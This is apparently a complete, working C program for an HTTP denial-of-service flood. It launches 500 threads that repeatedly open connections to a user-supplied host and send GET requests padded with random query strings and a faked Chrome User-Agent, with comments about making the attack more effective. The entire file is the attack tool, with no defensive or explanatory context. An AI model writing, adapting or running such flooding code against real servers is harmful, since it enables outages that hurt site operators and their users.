 #include <stdio.h>
 #include <stdlib.h>
 #include <string.h>
 #include <sys/socket.h>
 #include <netinet/in.h>
 #include <arpa/inet.h>
 #include <unistd.h>
 #include <pthread.h>
 #include <netdb.h>
 #include <time.h>
 #include <signal.h>

 #define DEFAULT_PORT 80
 #define NUM_THREADS 500 // Increased threads for better effect.
 #define PAYLOAD_SIZE 1024 // Larger payload

 volatile sig_atomic_t running = 1;

 void sigint_handler(int signum) {
     running = 0;
     printf("\nAttack stopped.\n");
 }

 char *generate_random_payload() {
    char *payload = (char *)malloc(PAYLOAD_SIZE + 1);
     if (!payload) {
         perror("Memory allocation failed");
         exit(1);
     }
     const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
     for (int i = 0; i < PAYLOAD_SIZE; i++) {
         payload[i] = charset[rand() % (sizeof(charset) - 1)];
     }
     payload[PAYLOAD_SIZE] = '\0';
     return payload;
 }

 void *attack_thread(void *arg) {
     char *hostname = (char *)arg;
     int port = DEFAULT_PORT;
     struct sockaddr_in target_addr;
     struct hostent *server;
     int sock;
     char *payload;
     char request[2048]; // Increased request buffer size

     while (running) {
         sock = socket(AF_INET, SOCK_STREAM, 0);
         if (sock < 0) {
             continue;
         }

         server = gethostbyname(hostname);
         if (server == NULL) {
             close(sock);
             continue;
         }

         memset(&target_addr, 0, sizeof(target_addr));
         target_addr.sin_family = AF_INET;
         memcpy(&target_addr.sin_addr.s_addr, server->h_addr, server->h_length);
         target_addr.sin_port = htons(port);

         if (connect(sock, (struct sockaddr *)&target_addr, sizeof(target_addr)) < 0) {
             close(sock);
             continue;
         }

         payload = generate_random_payload();
         snprintf(request, sizeof(request), "GET /?%s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36\r\n\r\n", payload, hostname);

         send(sock, request, strlen(request), 0);
         free(payload);
         close(sock);
         usleep(rand() % 10000); // Add a small random delay
     }
     return NULL;
 }

 int main(int argc, char *argv[]) {
     if (argc != 2) {
         fprintf(stderr, "Usage: %s <hostname>\n", argv[0]);
         return 1;
     }

     srand(time(NULL));
     pthread_t threads[NUM_THREADS];
     int i;

     signal(SIGINT, sigint_handler);

     for (i = 0; i < NUM_THREADS; i++) {
         if (pthread_create(&threads[i], NULL, attack_thread, argv[1]) != 0) {
             perror("Thread creation failed");
             return 1;
         }
     }

     for (i = 0; i < NUM_THREADS; i++) {
         pthread_join(threads[i], NULL);
     }

     return 0;
 }